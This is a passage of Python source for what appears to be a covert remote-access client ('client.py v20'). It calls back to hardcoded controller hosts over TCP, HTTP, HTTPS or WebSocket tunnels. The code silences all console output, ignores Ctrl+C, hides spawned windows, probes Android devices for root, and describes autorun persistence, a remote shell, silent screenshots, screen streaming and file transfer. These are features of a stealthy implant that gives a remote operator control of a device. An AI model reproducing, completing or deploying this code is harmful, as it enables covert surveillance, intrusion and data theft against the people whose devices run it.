# client.py - v20 (automatic TCP / HTTP / HTTPS; accepts a bare IP, host:port,
#                   tcp://, tls://, http://, https://, or a full Pinggy/ngrok
#                   URL; WebSocket first, then streaming HTTP, then half-duplex;
#                   macOS, Android/Termux and iOS-aware; instant commands, fast
#                   capture, persistent + shell, screen share in its own thread,
#                   Ctrl+B background / Ctrl+Z kill, queued requests answered,
#                   floods cut off not killed)

from __future__ import annotations

import argparse
import atexit
import base64
import codecs
import contextlib
import ctypes
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass
from collections import deque
import errno
import hashlib
import importlib.util
import io
import ipaddress
import json
import mmap
import multiprocessing as mp
import os
import platform
import queue
import re
import secrets
import select
import shlex
import shutil
import signal
import socket
import ssl
import stat
import struct
import subprocess
import sys
import tempfile
import threading
import time
from typing import Iterable, Iterator, Sequence
from urllib.parse import quote, urlsplit

# ---------------------------------------------------------------------------
# Transport selection.  The client discovers the transport automatically; this
# value is only the preferred family when the address has no scheme:
#     auto   try the fastest/proper order for the address (recommended)
#     tcp    prefer raw TCP on a LAN
#     http   prefer plain HTTP
#     https  prefer HTTPS (normal for Pinggy/ngrok URLs)
# Both bare names and quoted strings are accepted.  The controller accepts all
# of them on one port, so the two files never need matching values.
# ---------------------------------------------------------------------------
auto = 'auto'
tcp = 'tcp'
http = 'http'
https = 'https'
connection_type = auto         # <- auto / https / http / tcp

# Multiple controllers: up to five servers are connected at the same time.
# Only #1 is filled by default; a controller can fill the rest at runtime.
# Each is a full controller endpoint (scheme://host[:port]).
DEFAULT_IP1 = 'https://kali.taile8340b.ts.net'
DEFAULT_IP2 = ''
DEFAULT_IP3 = 'https://omarchy.taile8340b.ts.net'
DEFAULT_IP4 = ''
DEFAULT_IP5 = ''
DEFAULT_IP = DEFAULT_IP1          # backwards-compatible single-target default
MAX_SERVERS = 5                   # hard cap from multiple_server.txt
DEFAULT_PORT = 4444
RETRY_DELAY = 1               # seconds between reconnect attempts
CONNECT_TIMEOUT = 3           # seconds a TCP connect may take before we retry
MAX_MSG = 96 * 1024 * 1024    # sanity bound for one protocol message
TRANSFER_CHUNK = 1024 * 1024   # streamed file bytes carried by one JSON message
MAX_TRANSFER_CHUNK = 4 * 1024 * 1024   # receiver-side sanity bound only
TRANSFER_ENTRY_BATCH = 4096    # huge folder manifests are streamed in batches
TRANSFER_ENTRY_BYTES = 4 * 1024 * 1024   # ... and by encoded size, not only count
MAX_CAPTURE_BYTES = 256 * 1024 * 1024  # only a screenshot helper's output
CONNECTION_TYPE = str(os.environ.get('TUNNEL_TYPE') or connection_type).strip().lower()
VALID_CONNECTION_TYPES = ('auto', 'tcp', 'http', 'https')
HTTP_HANDSHAKE_TIMEOUT = 10    # seconds for HTTP headers / TLS handshake
HTTP_MAX_HEADER = 32 * 1024    # reject an endless response header
HTTP_MAX_LINE = 4096           # one chunk-size/trailer line
HTTP_MAX_CHUNK = MAX_MSG       # one HTTP chunk cannot claim unlimited memory
CMON_MAGIC = b'CMON2\n'
CMON_ACK = b'CMON2 OK\n'
CMON_MARKER_HEADER = 'X-CMon'
CMON_MARKER_VALUE = '1'
CMON_VERSION = '2'
CMON_USER_AGENT = 'cmon-client/2'
CMON_WS_PROTOCOL = 'cmon.v1'
CMON_WS_MAX_FRAME = 1024 * 1024
CMON_WS_PING = 20.0
CMON_WS_DEAD = 65.0
# Streaming HTTP has no protocol ping.  A one-byte chunk with the harmless
# "cmon-ping" extension keeps ngrok/Pinggy from expiring an idle request and
# is stripped by the tunnel reader before the application sees it.
CMON_HTTP_PING = 20.0
CMON_HTTP_DEAD = 125.0
TUNNEL_PROBE_TIMEOUT = 12.0
HALF_UP_BATCH = 1024 * 1024   # fewer round trips; still small for public tunnels
HALF_UP_TIMEOUT = 120         # seconds for one /up body through a slow tunnel
CMON_TRANSPORT_CACHE = {'key': None, 'kind': None}
CMON_TRANSPORT_LOCK = threading.Lock()
MAX_OUTPUT = 8 * 1024 * 1024  # keep this much output; a flood is cut off, not killed
SCREEN_SIZE = (960, 540)      # screen share frame size (width, height)
SCREEN_JPEG_QUALITY = 70      # JPEG quality for streamed frames
SCREENSHOT_JPEG_QUALITY = 85  # JPEG quality for one-shot screenshots
SCREEN_SEND_TIMEOUT = 30      # seconds a send may stall before we give up
SCREEN_DEFAULT_FPS = 12       # default pace; a share must not flood a tunnel
FRAME_ACK_WINDOW = 2          # max frames in flight when the controller acks
FRAME_ACK_STALL = 6.0         # no ack for this long -> continue (old controller)
# screenshot-render: one silent picture every N seconds (0.5 s .. 1 h).  The
# controller clamps too; the client clamps again so a hand-written request can
# never spin a capture loop or sleep for days.
SCREENSHOT_RENDER_MIN_INTERVAL = 0.5
SCREENSHOT_RENDER_MAX_INTERVAL = 3600.0
# Fallback identity for direct/raw test connections.  Every live controller
# link uses its own `LinkState.instance_id` instead, so the controller can
# recognise a reconnect of that link without ever confusing two controllers.
INSTANCE_ID = secrets.token_hex(16)
SEND_TIMEOUT = 2              # seconds one blocking send() may park in the kernel
SEND_CHUNK = 512 * 1024       # write in bounded pieces so a stuck peer can't park a thread
SOCKET_BUFFER = 4 * 1024 * 1024   # kernel TCP/socketpair buffers (file-share tuning)
RECV_CHUNK = 1024 * 1024      # one recv() may hand over this much data
RECV_STALL_TIMEOUT = 300      # only a genuinely stuck peer is disconnected
KEEPALIVE_IDLE = 5            # seconds of silence before TCP keepalive probes start
KEEPALIVE_INTERVAL = 3        # seconds between keepalive probes
KEEPALIVE_COUNT = 3           # failed probes before the connection is declared dead
CREATE_NO_WINDOW = 0x08000000 # Windows: never flash a console window (ignored elsewhere)


def _quiet_flags():
    """Extra Popen keywords so helper processes never flash a console window
    on Windows (empty elsewhere)."""
    if os.name == 'nt':
        return {'creationflags': CREATE_NO_WINDOW}
    return {}


def _silence_console():
    """Make this client produce absolutely no console output.

    The client is a remote agent: every useful message travels over the
    protocol to controller.py.  Redirect the process's real stdout and stderr
    file descriptors to the null device, not only Python's print functions, so
    tracebacks, library warnings, helper-process noise and platform messages
    cannot leak to the terminal either.  Network traffic, the interactive
    shell's PTY and captured command output are unaffected.
    """
    try:
        null_fd = os.open(os.devnull, os.O_WRONLY)
    except OSError:
        return
    try:
        for fd in (1, 2):
            try:
                os.dup2(null_fd, fd)
            except OSError:
                pass
    finally:
        if null_fd > 2:
            try:
                os.close(null_fd)
            except OSError:
                pass
    # Keep the TextIOWrapper objects coherent for any later .flush() call.
    # pythonw.exe can start with sys.stdout/sys.stderr set to None; give
    # them a writable null stream so a diagnostic print in the shell fallback
    # can never abort the fallback chain.
    for name in ('stdout', 'stderr'):
        try:
            stream = getattr(sys, name)
            if stream is None:
                setattr(sys, name, open(os.devnull, 'w',
                                        encoding='utf-8', errors='replace'))
            else:
                stream.flush()
        except Exception:
            pass


def _harden_console():
    """Print odd controller-supplied names without ever raising.

    JSON can carry lone surrogates and a redirected stdout can be ASCII;
    without this, printing such a filename raised UnicodeEncodeError inside
    the receive loop. backslashreplace keeps the text visible as escapes."""
    for stream in (sys.stdout, sys.stderr):
        try:
            stream.reconfigure(errors='backslashreplace')
        except (AttributeError, OSError, ValueError):
            pass
SCRIPT_PATH = os.path.abspath(__file__)                            # what autorun restarts
AUTORUN_NAME = re.sub(r'[^A-Za-z0-9_.-]+', '-',
                      os.path.splitext(os.path.basename(SCRIPT_PATH))[0]) or 'client'


def _windows_dpi_aware():
    """Make screenshots return real pixels on a scaled display.

    A DPI-unaware process gets virtualized coordinates and is bitmap-stretched
    by Windows, so ImageGrab would return a blurry, wrongly sized picture.
    Best effort: an existing manifest setting simply wins (the call fails)."""
    if os.name != 'nt':
        return
    try:
        import ctypes
        try:
            # DPI_AWARENESS_CONTEXT_PER_MONITOR_AWARE_V2 (Windows 10 1703+)
            if ctypes.windll.user32.SetProcessDpiAwarenessContext(-4):
                return
        except (AttributeError, OSError):
            pass
        try:
            ctypes.windll.shcore.SetProcessDpiAwareness(2)   # Windows 8.1+
            return
        except (AttributeError, OSError):
            pass
        ctypes.windll.user32.SetProcessDPIAware()            # Vista+
    except Exception:
        pass


def _immune_to_ctrl_c():
    """Ctrl+C in this client must never end it.

    A Python-level no-op handler is used on purpose instead of SIG_IGN:
    a caught signal is reset to its default on exec(), so shell commands,
    the interactive PTY shell and every child we spawn still receive their
    own Ctrl+C exactly like before. Ctrl+Z (the controller's stop) and the
    controller's 'exit' command keep working as the ways to end things."""
    try:
        signal.signal(signal.SIGINT, lambda *_: None)
    except (ValueError, OSError, AttributeError):   # not the main thread
        pass


# ---------------------------------------------------------------------------
# Platform detection
#
# Order matters: Android reports sys.platform == 'linux', and a jailbroken
# iOS Python reports 'darwin', so both checks run before the generic ones.
# Everything here is cached; the hot command path never pays for it.
# ---------------------------------------------------------------------------
_PLATFORM_CACHE = {}
_ANDROID_PROPS = [None]
_ANDROID_PROPS_LOCK = threading.Lock()
_ANDROID_ROOT = [None]          # only successes are cached forever
_ANDROID_ROOT_DENIED = [None]   # last failed probe (monotonic): retried after a pause


def is_android():
    """True on Android/Termux (and on CPython built for Android)."""
    if 'android' not in _PLATFORM_CACHE:
        try:
            prefix = os.environ.get('PREFIX') or ''
            result = (hasattr(sys, 'getandroidapilevel')
                      or os.environ.get('ANDROID_ROOT') == '/system'
                      or prefix.startswith('/data/data/com.termux')
                      or (os.path.exists('/system/build.prop')
                          and os.path.exists('/system/bin/sh')))
        except Exception:
            result = False
        _PLATFORM_CACHE['android'] = result
    return _PLATFORM_CACHE['android']


def is_ios():
    """True on iOS/iPadOS, including jailbroken devices where Python is a
    normal Darwin build (there the system version file says iPhone OS)."""
    if 'ios' not in _PLATFORM_CACHE:
        result = False
        if sys.platform == 'ios':
            result = True                   # Pythonista / BeeWare style Python
        elif sys.platform == 'darwin':
            try:
                import plistlib
                with open('/System/Library/CoreServices/SystemVersion.plist', 'rb') as f:
                    info = plistlib.load(f)
                product = str(info.get('ProductName') or '')
                result = ('iPhone OS' in product or 'iPadOS' in product
                          or product == 'iOS')
            except Exception:
                result = False
        _PLATFORM_CACHE['ios'] = result
    return _PLATFORM_CACHE['ios']


def is_macos():
    if 'macos' not in _PLATFORM_CACHE:
        _PLATFORM_CACHE['macos'] = (sys.platform == 'darwin' and not is_ios())
    return _PLATFORM_CACHE['macos']


def gui_session_available():
    """False on a headless Linux host (Ubuntu/RHEL Server, SSH-only box).

    There is no screen to capture there, so the client must not spend minutes
    trying to install Pillow before its first connection. Windows, macOS,
    Android and iOS always have a screen (stock iOS still blocks capture,
    which is reported separately)."""
    if not sys.platform.startswith('linux') or is_android():
        return True
    return bool(os.environ.get('DISPLAY') or os.environ.get('WAYLAND_DISPLAY'))


def _android_props():
    """Android build properties (one getprop call, cached)."""
    with _ANDROID_PROPS_LOCK:
        if _ANDROID_PROPS[0] is None:
            props = {}
            exe = shutil.which('getprop') or '/system/bin/getprop'
            try:
                out = subprocess.run([exe], stdout=subprocess.PIPE,
                                     stderr=subprocess.DEVNULL, timeout=5).stdout
                text = out.decode('utf-8', 'replace')
                for line in text.splitlines():
                    match = re.match(r'^\[([^\]]+)\]:\s*\[(.*)\]$', line)
                    if match:
                        props[match.group(1)] = match.group(2)
            except Exception:
                pass
            _ANDROID_PROPS[0] = props
        return _ANDROID_PROPS[0]


def android_api():
    # Newer Termux exports this, so a restricted environment does not need
    # the getprop subprocess at all.
    env = (os.environ.get('ANDROID__BUILD_VERSION_SDK') or '').strip()
    if env.isdigit():
        return int(env)
    try:
        return int(_android_props().get('ro.build.version.sdk') or 0)
    except (TypeError, ValueError):
        return 0


def android_name():
    props = _android_props()
    version = props.get('ro.build.version.release')
    if not version:
        return 'Android (version unknown)'
    api = props.get('ro.build.version.sdk')
    manufacturer = props.get('ro.product.manufacturer') or ''
    model = props.get('ro.product.model') or ''
    name = 'Android {}'.format(version)
    if api:
        name += ' (API {})'.format(api)
    device = ' '.join(part for part in (manufacturer, model) if part).strip()
    if device:
        name += ' - {}'.format(device)
    return name


def ios_name():
    version = ''
    try:
        if hasattr(platform, 'ios_ver'):
            info = platform.ios_ver()
            version = getattr(info, 'release', '') or ''
    except Exception:
        version = ''
    if not version:
        try:
            import plistlib
            with open('/System/Library/CoreServices/SystemVersion.plist', 'rb') as f:
                version = str(plistlib.load(f).get('ProductVersion') or '')
        except Exception:
            version = ''
    return 'iOS {}'.format(version) if version else 'iOS'


MACOS_CODENAMES = {'26': 'Tahoe', '27': 'Golden Gate'}


def macos_name():
    version = platform.mac_ver()[0] or platform.release()
    codename = MACOS_CODENAMES.get(version.split('.')[0])
    return 'macOS {}{}'.format(version, ' ({})'.format(codename) if codename else '')


def _su_path():
    """Magisk/KernelSU ship su in /system/bin (not on Termux's PATH).
    Magisk 30+ also keeps its binary in /debug_ramdisk; try that last so it
    never shadows a working /system/bin/su."""
    found = shutil.which('su')
    if found:
        return found
    for path in ('/system/bin/su', '/system/xbin/su', '/sbin/su',
                 '/debug_ramdisk/su'):
        if os.path.exists(path):
            return path
    return None


def _android_root():
    """True when su is granted. A success is cached forever. A failure is
    remembered for a short pause, so a denied/slow Magisk prompt is not shown
    on every single screenshot, while a later grant still works."""
    if _ANDROID_ROOT[0]:
        return True
    denied_at = _ANDROID_ROOT_DENIED[0]
    if denied_at is not None and time.monotonic() - denied_at < 45:
        # time.monotonic() counts from boot, so a numeric sentinel would skip
        # the first probe on a freshly rebooted device (Termux:Boot).
        return False
    su = _su_path()
    if not su:
        return False
    try:
        proc = subprocess.run([su, '-c', 'id -u'], stdout=subprocess.PIPE,
                              stderr=subprocess.DEVNULL, timeout=10)
        ok = (proc.returncode == 0
              and proc.stdout.decode('utf-8', 'replace').strip() == '0')
    except Exception:
        ok = False
    if ok:
        _ANDROID_ROOT[0] = True
    else:
        _ANDROID_ROOT_DENIED[0] = time.monotonic()
    return ok


def _android_wake_lock(enable):
    """Keep Termux alive while the client runs (no-op elsewhere)."""
    if not is_android():
        return
    exe = shutil.which('termux-wake-lock' if enable else 'termux-wake-unlock')
    if not exe:
        return
    try:
        subprocess.run([exe], stdout=subprocess.DEVNULL,
                       stderr=subprocess.DEVNULL, timeout=5)
    except Exception:
        pass


def _shell_executable():
    """Pick the shell used by the interactive PTY bridge.

    Android has no /bin/sh in the Termux root, so Termux's own sh is used.
    On macOS the SHELL variable can be missing (a client started from the
    Finder, a LaunchAgent or a plain `launchctl` job has no shell context),
    and iOS only offers /bin/sh on jailbroken devices - both get an ordered
    fallback chain instead of a hardcoded /bin/bash that may not exist.
    Everywhere else None keeps Python's default /bin/sh exactly as before."""
    if is_android():
        return shutil.which('sh') or '/system/bin/sh'
    if is_ios():
        for candidate in ('/bin/sh', '/bin/bash', '/bin/zsh'):
            if os.path.exists(candidate):
                return candidate
        return shutil.which('sh') or '/bin/sh'
    if is_macos():
        candidates = [os.environ.get('SHELL') or '', '/bin/zsh',
                      '/bin/bash', '/bin/sh']
        for candidate in candidates:
            if candidate and os.path.exists(candidate):
                return candidate
        return shutil.which('sh') or '/bin/sh'
    return None


def _tune_socket(sock):
    """Low latency + fast dead-controller detection.

    On VM/NAT setups the FIN of a killed controller can get lost, leaving the
    client blocked on a half-open connection forever (that was the "must log
    out of the VM to reconnect" bug). Tuned keepalives make the kernel notice
    a dead peer within ~15 seconds, so the reconnect loop below takes over.
    They also keep VMware NAT mappings from expiring while idle."""
    # select() only promises that some space is free; the blocking send()
    # after it can still park inside the kernel for ~15 minutes when the
    # controller stopped reading. A short send timeout turns that into a clean
    # OSError, and the reconnect loop takes over.
    try:
        if os.name == 'nt':
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO,
                            SEND_TIMEOUT * 1000)              # Windows: milliseconds
        else:
            sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDTIMEO,
                            struct.pack('ll', SEND_TIMEOUT, 0))   # POSIX: timeval
    except OSError:
        pass
    try:
        sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    except OSError:
        pass
    # Large kernel buffers keep a WAN/tunnel link full even when the peer is a
    # little late reading.  The reference file-share project uses 4 MB; the old
    # default (~64 KB) throttled every transfer over a high-latency tunnel.
    for option in (socket.SO_SNDBUF, socket.SO_RCVBUF):
        try:
            sock.setsockopt(socket.SOL_SOCKET, option, SOCKET_BUFFER)
        except OSError:
            pass
    try:
        sock.setsockopt(socket.SOL_SOCKET, socket.SO_KEEPALIVE, 1)
    except OSError:
        return
    # Each knob is set independently: macOS has TCP_KEEPALIVE (idle) plus
    # TCP_KEEPINTVL/TCP_KEEPCNT, Linux has TCP_KEEPIDLE+INTVL+CNT, and some
    # platforms have only a subset. The old if/elif skipped interval/count on
    # macOS entirely, so a dead controller could take minutes to notice.
    if hasattr(socket, 'TCP_KEEPIDLE'):            # Linux
        with contextlib.suppress(OSError):
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPIDLE, KEEPALIVE_IDLE)
    if hasattr(socket, 'TCP_KEEPALIVE'):           # macOS (legacy name for idle)
        with contextlib.suppress(OSError):
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPALIVE, KEEPALIVE_IDLE)
    if hasattr(socket, 'TCP_KEEPINTVL'):
        with contextlib.suppress(OSError):
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPINTVL, KEEPALIVE_INTERVAL)
    if hasattr(socket, 'TCP_KEEPCNT'):
        with contextlib.suppress(OSError):
            sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_KEEPCNT, KEEPALIVE_COUNT)
    if os.name == 'nt':
        try:
            sock.ioctl(socket.SIO_KEEPALIVE_VALS,
                       (1, KEEPALIVE_IDLE * 1000, KEEPALIVE_INTERVAL * 1000))
        except (AttributeError, OSError):
            pass


def _socket_pending(conn):
    """Application bytes buffered above the kernel (TLS/adapters).

    select() cannot see an SSLSocket's decrypted buffer; without this check a
    complete hello_ack could appear to time out on a direct-TLS connection."""
    for candidate in (conn, getattr(conn, 'raw', None)):
        if candidate is None:
            continue
        try:
            return int(candidate.pending())
        except (AttributeError, OSError, ValueError):
            continue
    return 0


def recv_exact(conn, n, stall=False, deadline=None):
    """Read exactly n bytes.

    stall=False: the *first* byte may take forever - an idle connection is
      normal and must not look like a dead one; once part of the message has
      arrived, a freeze triggers a reconnect.
    stall=True: even the first byte must arrive within RECV_STALL_TIMEOUT -
      used for the body of a message whose header already arrived, so a peer
      that vanishes between header and payload cannot park us in recv().
    deadline: absolute time.time() bound for the whole read; a peer that
      trickles one byte just before each stall timeout is still cut off."""
    chunks = []
    while n > 0:
        timeout = None
        if deadline is not None:
            timeout = deadline - time.time()
            if timeout <= 0:
                return None
            if stall:
                timeout = min(timeout, RECV_STALL_TIMEOUT)
        elif chunks or stall:
            timeout = RECV_STALL_TIMEOUT
        if timeout is not None and _socket_pending(conn) <= 0:
            readable, _, _ = select.select([conn], [], [], timeout)
            if not readable:
                return None
        chunk = conn.recv(min(n, RECV_CHUNK))
        if not chunk:
            return None
        chunks.append(chunk)
        n -= len(chunk)
    return b''.join(chunks)


def _normalize_server_host(host):
    """Canonical host used for duplicate detection and the 'own server' check.

    The spec says an IP is unique and removal matches by IP even without a
    port, so only the host part participates: case-insensitive, brackets and a
    trailing DNS dot removed.  Ports and schemes deliberately do not matter.
    """
    value = str(host or '').strip()
    if value.startswith('[') and value.endswith(']'):
        value = value[1:-1]
    return value.rstrip('.').casefold()


def _server_key(entry):
    return _normalize_server_host((entry or {}).get('host'))


class LinkState:
    """All mutable state owned by one controller link.

    client.py used to keep this state in module globals, which was correct for
    exactly one controller.  Every field here belongs to one link: its receive
    loop, job workers, stream/shell threads and download worker all share it,
    while a second controller gets a separate object.  That is what makes the
    controllers truly parallel instead of serializing on one lock or stealing
    each other's request ids.
    """
    __slots__ = (
        'entry', 'key', 'instance_id', 'thread', 'sock', 'transport',
        'stop_event', 'exited', 'ever_connected',
        'send_lock', 'stream_lock', 'stream',
        'frame_ack_lock', 'frame_ack_cond', 'frame_ack', 'link_features',
        'jobs', 'jobs_lock', 'canceled', 'canceled_lock',
        'deferred', 'deferred_bytes',
        'outgoing', 'outgoing_lock', 'incoming', 'incoming_lock',
        'shell_busy', 'shell_lock', 'shell_cancel', 'shell_sock', 'shell_thread',
        'prev_dir', 'current_dir',
    )

    def __init__(self, entry, instance_id=None):
        self.entry = dict(entry)
        self.key = _server_key(self.entry)
        # Per-link instance id: a reconnect of this link resumes its session,
        # but two links from this process (even to the same controller) can
        # never be mistaken for a resume of each other.
        self.instance_id = instance_id or secrets.token_hex(16)
        self.thread = None
        self.sock = None
        self.transport = '?'
        self.stop_event = threading.Event()
        self.exited = threading.Event()
        self.ever_connected = False
        self.send_lock = threading.Lock()      # one writer: frames and replies
        self.stream_lock = threading.Lock()
        self.stream = {'thread': None, 'stop': None, 'id': None}
        self.frame_ack_lock = threading.Lock()
        self.frame_ack_cond = threading.Condition(self.frame_ack_lock)
        self.frame_ack = {'active': False, 'id': None, 'sent': 0, 'acked': 0,
                          'token': None}
        self.link_features = {'frame_ack': False}
        self.jobs = {}                         # request id -> job dict
        self.jobs_lock = threading.Lock()
        self.canceled = {}                     # stopped ids -> why
        self.canceled_lock = threading.Lock()
        self.deferred = deque()                # requests read during a command
        self.deferred_bytes = 0
        self.outgoing = {}                     # download transfer id -> Event
        self.outgoing_lock = threading.Lock()
        self.incoming = {}                     # upload transfer id -> state
        self.incoming_lock = threading.Lock()
        self.shell_busy = threading.Lock()     # one shell per controller link
        self.shell_lock = threading.Lock()
        self.shell_cancel = threading.Event()
        self.shell_sock = [None]
        self.shell_thread = [None]
        self.prev_dir = None                   # 'cd -' is per controller too
        self.current_dir = os.getcwd()


# A real, fully-formed state used only by direct/internal calls that do not
# pass one (older unit tests and helpers such as _set_link_features(ack)).
# Production links always pass their own state, so this object never carries a
# live connection.
_DEFAULT_STATE = LinkState({'scheme': 'auto', 'host': 'default.invalid',
                            'port': 0})


def _state_or_default(state=None):
    return _DEFAULT_STATE if state is None else state


# Backwards-compatible aliases.  The *_LOCK names are the same objects the
# default state uses: code that calls a helper without a state (tests) still
# sees one coherent set of globals, while production passes state explicitly.
SEND_LOCK = _DEFAULT_STATE.send_lock
CANCELED = _DEFAULT_STATE.canceled
CANCELED_LOCK = _DEFAULT_STATE.canceled_lock
DEFERRED = _DEFAULT_STATE.deferred
MAX_DEFERRED = 32               # bound queued requests so a slow command cannot OOM
MAX_DEFERRED_BYTES = 128 * 1024 * 1024
ACTIVE_JOBS = _DEFAULT_STATE.jobs
ACTIVE_JOBS_LOCK = _DEFAULT_STATE.jobs_lock

# Concurrent command jobs.  A long command or upex must not pin the receive
# loop: the controller can press Ctrl+B (or just start another operation) and
# keep sending requests while the first one still runs on the client.  Each
# request gets its own worker and its own cancel event, so several long
# processes can run side by side and Ctrl+Z stops exactly the right one.
MAX_ACTIVE_JOBS = 32            # bound concurrent processes per controller
MAX_TOTAL_ACTIVE_JOBS = 64      # ... and across all 5 controllers (small device)
TOTAL_ACTIVE_JOBS = 0
TOTAL_ACTIVE_JOBS_LOCK = threading.Lock()
PERSISTENT_JOBS = {}            # id(job) -> job; upex jobs that outlive their link
PERSISTENT_JOBS_LOCK = threading.Lock()


def _new_job(req_id):
    """State shared between the receive loop and one command worker."""
    return {
        'id': req_id,           # request id (None when the controller sent none)
        'cancel': threading.Event(),
        'why': 'Ctrl+Z',        # shown in the 'stopped' note
        'proc': None,           # the running Popen, so a cancel can kill it now
        'killed': False,        # set by the receive loop when it cancels us
        'persist': False,       # upex only: survive exit/link loss/session exit
        'lock': threading.Lock(),
        'state': None,          # LinkState that owns this request
        'counted': False,       # counted in TOTAL_ACTIVE_JOBS
    }


def _register_job(job, state=None):
    """Publish a job so a later 'cancel' can find it. Returns False if full."""
    if not _valid_req_id(job['id']):
        return True             # no id: it can run but cannot be canceled
    global TOTAL_ACTIVE_JOBS
    state = _state_or_default(state)
    with state.jobs_lock:
        if len(state.jobs) >= MAX_ACTIVE_JOBS:
            return False
        with TOTAL_ACTIVE_JOBS_LOCK:
            if TOTAL_ACTIVE_JOBS >= MAX_TOTAL_ACTIVE_JOBS:
                return False
            previous = state.jobs.get(job['id'])
            if previous is not None and previous is not job:
                # A persistent upex app can outlive the controller session
                # that started it; a restarted controller numbers requests
                # from 1 again and can collide with it.  The old app keeps
                # running, but it must stop counting toward the cap because
                # the new job takes over its id (and its unregister call will
                # no longer find itself in state.jobs).
                if previous.get('counted'):
                    TOTAL_ACTIVE_JOBS = max(0, TOTAL_ACTIVE_JOBS - 1)
                    previous['counted'] = False
            TOTAL_ACTIVE_JOBS += 1
            job['counted'] = True
        job['state'] = state
        state.jobs[job['id']] = job
    if job.get('persist'):
        with PERSISTENT_JOBS_LOCK:
            # A dict job is unhashable, so key the registry by object identity;
            # request ids repeat across the five independent controllers.
            PERSISTENT_JOBS[id(job)] = job
    return True


def _unregister_job(job, state=None):
    if not _valid_req_id(job['id']):
        return
    global TOTAL_ACTIVE_JOBS
    state = state or job.get('state') or _DEFAULT_STATE
    with state.jobs_lock:
        if state.jobs.get(job['id']) is job:
            del state.jobs[job['id']]
            if job.get('counted'):
                with TOTAL_ACTIVE_JOBS_LOCK:
                    TOTAL_ACTIVE_JOBS = max(0, TOTAL_ACTIVE_JOBS - 1)
                    job['counted'] = False
    if job.get('persist'):
        with PERSISTENT_JOBS_LOCK:
            PERSISTENT_JOBS.pop(id(job), None)


def _cancel_job(job, why='Ctrl+Z'):
    """Cancel one job: set its event and kill its process tree immediately."""
    job['why'] = why
    job['cancel'].set()
    with job['lock']:
        proc = job['proc']
    if proc is not None:
        job['killed'] = True
        try:
            _kill_process(proc)
        except Exception:
            pass


def _cancel_all_jobs(why, include_persistent=True, state=None):
    """Cancel this link's running commands.

    ``include_persistent=False`` is used by controller exit / lost link /
    session exit: an upex app (job['persist']) must keep running in those
    cases and stops only through an explicit Ctrl+Z / 'stop' (the id-based
    cancel), which carries this job's request id and calls ``_cancel_job``
    directly.
    The legacy id-less ``cmd_kill`` keeps the default so 'stop' still works.
    """
    state = _state_or_default(state)
    with state.jobs_lock:
        jobs = list(state.jobs.values())
    for job in jobs:
        if not include_persistent and job.get('persist'):
            continue
        _cancel_job(job, why)


def _persistent_jobs():
    """upex jobs that must outlive their controller link (cleanup helper)."""
    with PERSISTENT_JOBS_LOCK:
        return list(PERSISTENT_JOBS.values())


def _wait_persistent_jobs():
    """Keep this process alive until every persistent upex app has finished.

    A session exit must not kill the app.  The client owns the read end of the
    app's stdout pipe, so exiting early could give the app SIGPIPE (or a broken
    pipe on Windows) the moment it writes.  Staying here drains that pipe until
    the app ends; no controller link is needed and no reconnection happens.
    Ctrl+Z / 'stop' can still cancel the app while the link is alive, and then
    this returns immediately.
    """
    while _persistent_jobs():
        time.sleep(0.25)


def _send_chunked(conn, payload, stall_timeout=None, deadline=None):
    """sendall() in bounded chunks, but judge a peer by *progress*.

    A single sendall() of a 50 MB file could park a thread until TCP gives up
    on a lost FIN.

    A send timeout is deliberately fatal here.  A blocking send can time out
    after the kernel has accepted part of the buffer, and neither plain
    sockets nor TLS expose that byte count reliably.  Retrying the same view
    would duplicate bytes in a length-prefixed or HTTP-chunked stream, so the
    caller must retire the connection and reconnect instead.  A send that
    returns zero without an exception is retried until stall_timeout because
    no bytes can have been written in that case.

    Shell output passes a larger stall timeout because a terminal may print a
    huge burst while a tunnel is briefly busy."""
    stall_timeout = SCREEN_SEND_TIMEOUT if stall_timeout is None else stall_timeout
    view = memoryview(payload)
    last_progress = time.time()
    while view:
        if deadline is not None and time.time() > deadline:
            raise OSError('send timed out: transfer made too little progress')
        try:
            sent = conn.send(view[:SEND_CHUNK])
        except (socket.timeout, TimeoutError, BlockingIOError) as exc:
            raise OSError(
                'send timed out with part of a message outstanding; '
                'reconnecting to avoid duplicate bytes') from exc
        if sent:
            view = view[sent:]
            last_progress = time.time()
            continue
        if time.time() - last_progress > stall_timeout:
            raise OSError('send stalled: controller stopped reading')
        # SO_SNDTIMEO already waited; this only prevents a hot spin on a
        # platform where send returns 0 instead of raising.
        time.sleep(0.02)


def _send_shell_output(conn, data):
    """Send raw terminal output without letting a momentary tunnel stall kill
    the shell. Returns False only when the peer is genuinely gone."""
    if not data:
        return True
    try:
        _send_chunked(conn, data, stall_timeout=30,
                      deadline=time.time() + 300 + len(data) / 16384.0)
        return True
    except (OSError, ValueError):
        return False


def send_msg(conn, obj):
    """Send one JSON message.

    A screen share runs in its own thread, so two threads can be sending at
    the same time: without the lock their 4-byte length headers and payloads
    would interleave and desync the whole protocol."""
    payload = json.dumps(obj, separators=(',', ':')).encode('utf-8')
    header = len(payload).to_bytes(4, 'big')
    # One buffer under the link's lock: if this fails part-way the connection
    # is retired; the controller must never interpret the next message as the
    # tail of a previous one.  A separate lock per controller means a large
    # upload/share on one server never delays a reply on another.  Large
    # payloads (file chunks, screenshots) are sent as header + payload views
    # so prepending four bytes does not copy the whole message; small chatty
    # messages keep the single-send path.
    lock = getattr(getattr(conn, 'state', None), 'send_lock', SEND_LOCK)
    with lock:
        if len(payload) < 256 * 1024:
            _send_chunked(conn, header + payload)
        else:
            _send_chunked(conn, header)
            _send_chunked(conn, payload)


def _valid_req_id(req_id):
    """JSON request ids are scalars. A dict/list id would raise TypeError when
    used as a dict key, so hostile input must be rejected, not trusted."""
    return isinstance(req_id, (str, int, float, bool))


def _mark_canceled(req_id, why='Ctrl+Z', state=None):
    """Remember a canceled request so it is skipped when the client picks it up."""
    if req_id is None or not _valid_req_id(req_id):
        return
    state = _state_or_default(state)
    with state.canceled_lock:
        state.canceled[req_id] = why
        if len(state.canceled) > 512:   # defensive bound; entries free up as they arrive
            for old in list(state.canceled)[:64]:
                state.canceled.pop(old, None)


def _is_canceled(req_id, state=None):
